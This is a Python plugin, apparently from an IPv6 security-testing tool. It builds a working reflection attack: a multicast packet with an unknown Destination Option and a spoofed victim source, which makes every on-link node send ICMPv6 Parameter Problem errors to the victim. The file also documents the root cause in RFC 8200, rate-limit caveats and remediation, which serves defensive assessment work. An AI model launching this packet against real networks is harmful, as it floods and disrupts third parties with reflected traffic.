"""Unknown-option multicast Parameter-Problem reflection (survey 2.6).

Root cause: the two high-order bits of an IPv6 option type tell a node what to do when
it does not recognise the option. Value 10 means "discard the packet and send an ICMPv6
Parameter Problem to the source" - and RFC 8200 keeps sending that error even when the
destination was a multicast address (only the 11 variant suppresses it for multicast).
So a single packet to an all-nodes multicast carrying a Destination Options header with
an unknown 10xxxxxx option makes every on-link node reply with a Parameter Problem. With
a spoofed source this is a reflection/amplification primitive aimed at that victim.
"""
from __future__ import annotations

from scapy.layers.inet6 import HBHOptUnknown, ICMPv6EchoRequest, IPv6

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class UnknownOption(AttackPlugin):
    id = "exthdr-unknown-option"
    name = "Unknown-option multicast reflection"
    category = "exthdr"
    aliases = ("unknown-option", "param-problem-reflect")
    description = (
        "Send a multicast packet with an unknown '10' Destination option so every on-link "
        "node answers with an ICMPv6 Parameter Problem - a reflection/amplification test."
    )
    survey_ref = "2.6"
    rfc_refs = ("RFC 8200 Sec 4.2", "RFC 4443 Sec 3.4")
    efficacy = (
        "Reflection only where on-link nodes emit Parameter Problem for an unknown option and "
        "the path forwards multicast; rate-limited ICMPv6 error generation (RFC 4443) caps "
        "amplification."
    )
    severity = "medium"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("dst", "destination (multicast triggers every on-link node)",
                         default=wire.ALL_NODES),
            PluginOption("reflect", "spoofed source victim that receives the Parameter Problems",
                         default=None),
            PluginOption("otype", "option type byte (high bits 10 => discard + send ICMP)",
                         default=0x80, type=lambda s: int(str(s), 0)),
            PluginOption("dst-mac", "explicit dst MAC for a unicast destination", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        dst = ctx.opt("dst") or wire.ALL_NODES
        src_ip = ctx.opt("reflect") or ctx.src_ip
        otype = int(ctx.opt("otype", 0x80))

        opt = HBHOptUnknown(otype=otype, optdata=b"\x00\x00")
        dst_mac = wire.peer_mac(dst, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        eth = wire.ether_for(dst, src_mac, dst_mac)
        return [eth / IPv6(src=src_ip, dst=dst) / wire.dest_opts([opt]) / ICMPv6EchoRequest()]

    def remediation(self) -> str:
        return (
            "Rate-limit ICMPv6 error generation (RFC 4443 Sec 2.4) and do not emit "
            "Parameter Problem for options in packets sent to a multicast destination; "
            "filter spoofed sources with BCP 38 / RFC 2827 ingress filtering."
        )
